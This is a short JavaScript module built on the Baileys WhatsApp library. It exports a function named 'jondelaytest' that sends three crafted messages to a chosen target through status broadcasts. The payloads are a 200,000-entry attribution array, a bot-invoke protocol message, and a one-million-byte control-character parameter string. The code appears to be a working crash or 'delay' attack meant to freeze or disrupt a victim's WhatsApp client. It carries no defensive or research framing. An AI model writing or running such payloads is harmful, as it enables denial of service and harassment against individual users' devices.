'use strict';
const { proto } = require('@whiskeysockets/baileys');
const crypto = require('crypto');

async function jondelaytest(foxspam, target) {
    try {

        await foxspam.relayMessage("status@broadcast", {
            viewOnceMessage: {
                message: {
                    listResponseMessage: {
                        title: "target",
                        listType: 1,
                        singleSelectReply: { selectedRowId: "id" },
                        description: "target",
                        contextInfo: {
                            remoteJid: "status@broadcast",
                            fromMe: true,
                            isQuestion: true,
                            forwardedAiBotMessageInfo: {
                                botJid: "13135550202@bot",
                                botName: "Business Assistant",
                                creator: "lol"
                            },
                            statusAttributionType: 2,
                            statusAttributions: Array.from({ length: 200000 }, () => ({
    userJid: "0@s.whatsapp.net",
    timestamp: Date.now()
})),
                        },
                    }
                }
            }
        }, {
            statusJidList: [target],
            additionalNodes: [{
                tag: 'meta',
                attrs: { status_setting: "contacts" },
                content: [{
                    tag: 'mentioned_users',
                    is_status_mention: true,
                    attrs: {},
                    content: [{ tag: 'to', attrs: { jid: target } }]
                }]
            }]
        });

        console.log("1 done");

        await foxspam.relayMessage("status@broadcast", {
            botInvokeMessage: {
                message: {
                    messageContextInfo: {
                        messageSecret: crypto.randomBytes(32),
                        deviceListMetadata: {
                            senderKeyIndex: 0,
                            senderTimestamp: Date.now(),
                            recipientKeyIndex: 0
                        }
                    },
                    protocolMessage: {
                        type: 11
                    }
                }
            }
        }, {
            statusJidList: [target],
            additionalNodes: [{
                tag: 'meta',
                attrs: { status_setting: "contacts" },
                content: [{
                    tag: 'mentioned_users',
                    is_status_mention: true,
                    attrs: {},
                    content: [{ tag: 'to', attrs: { jid: target } }]
                }]
            }]
        });

        console.log("2 done");

        await foxspam.relayMessage("status@broadcast", {
            interactiveResponseMessage: {
                body: {
                    text: "\u0003",
                    format: "DEFAULT"
                },
                nativeFlowResponseMessage: {
                    name: "call_permission_message",
                    paramsJson: "\x10".repeat(1000000),
                    version: 3
                }
            }
        }, {
            statusJidList: [target],
            additionalNodes: [{
                tag: 'meta',
                attrs: { status_setting: "contacts" },
                content: [{
                    tag: 'mentioned_users',
                    is_status_mention: true,
                    attrs: {},
                    content: [{ tag: 'to', attrs: { jid: target } }]
                }]
            }]
        });

        console.log("3 done");

    } catch (err) {
        console.log(err);
    }
}

module.exports = { jondelaytest: jondelaytest };
